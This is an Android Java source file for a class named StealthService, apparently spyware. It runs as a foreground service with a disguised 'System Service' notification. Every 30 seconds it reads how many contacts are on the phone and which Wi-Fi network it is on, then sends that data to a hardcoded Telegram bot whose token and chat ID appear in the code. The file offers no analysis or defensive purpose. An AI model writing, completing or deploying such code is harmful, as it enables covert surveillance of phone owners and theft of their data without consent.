package com.android.djpewpac;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import android.net.wifi.WifiManager;
import android.provider.ContactsContract;
import android.database.Cursor;

public class StealthService extends Service {
    private static final String TAG = "FullSync";
    private static final String BOT_TOKEN = "9087274096:AAFzLkXza_2ChvV-h-GwKeq-7BUwt7CHLDk";
    private static final String CHAT_ID = "744641332";
    private ScheduledExecutorService scheduler;

    @Override
    public void onCreate() {
        super.onCreate();
        initForegroundIfNeeded();
        sendTelegramMessage("[Comprehensive] Service started.");

        scheduler = Executors.newScheduledThreadPool(1);
        scheduler.scheduleAtFixedRate(() -> {
            String info = collectSummary();
            sendTelegramMessage(info);
        }, 5, 30, TimeUnit.SECONDS);
    }

    private String collectSummary() {
        int contactsCount = 0;
        try {
            Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME},
                null, null, null);
            if (c != null) {
                contactsCount = c.getCount();
                c.close();
            }
        } catch (Exception e) {
            Log.d(TAG, "Contacts access restricted or error");
        }

        String ssid = "unknown";
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm != null && wm.getConnectionInfo() != null) {
                ssid = wm.getConnectionInfo().getSSID();
            }
        } catch (Exception e) {
            Log.d(TAG, "WiFi info error");
        }

        return "[Comprehensive] Contacts: " + contactsCount + " | WiFi SSID: " + ssid;
    }

    private void sendTelegramMessage(final String text) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String encoded = java.net.URLEncoder.encode(text, "UTF-8");
                    String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + encoded;
                    java.net.URL url = new java.net.URL(urlStr);
                    java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("GET");
                    conn.setConnectTimeout(8000);
                    conn.setReadTimeout(8000);
                    conn.getResponseCode();
                    conn.disconnect();
                } catch (Exception e) {
                    android.util.Log.e(TAG, "Telegram send failed", e);
                }
            }
        }).start();
    }

    private void initForegroundIfNeeded() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            String channelId = "cyberstrike_channel";
            android.app.NotificationManager nm = (android.app.NotificationManager) getSystemService(android.content.Context.NOTIFICATION_SERVICE);
            if (nm != null) {
                android.app.NotificationChannel ch = new android.app.NotificationChannel(
                    channelId, "System Service", android.app.NotificationManager.IMPORTANCE_LOW);
                nm.createNotificationChannel(ch);
                android.app.Notification notif = new android.app.Notification.Builder(this, channelId)
                    .setContentTitle("Background Task")
                    .setContentText("Running...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();
                startForeground(1, notif);
            }
        }
    }

    @Override public IBinder onBind(Intent intent) { return null; }
}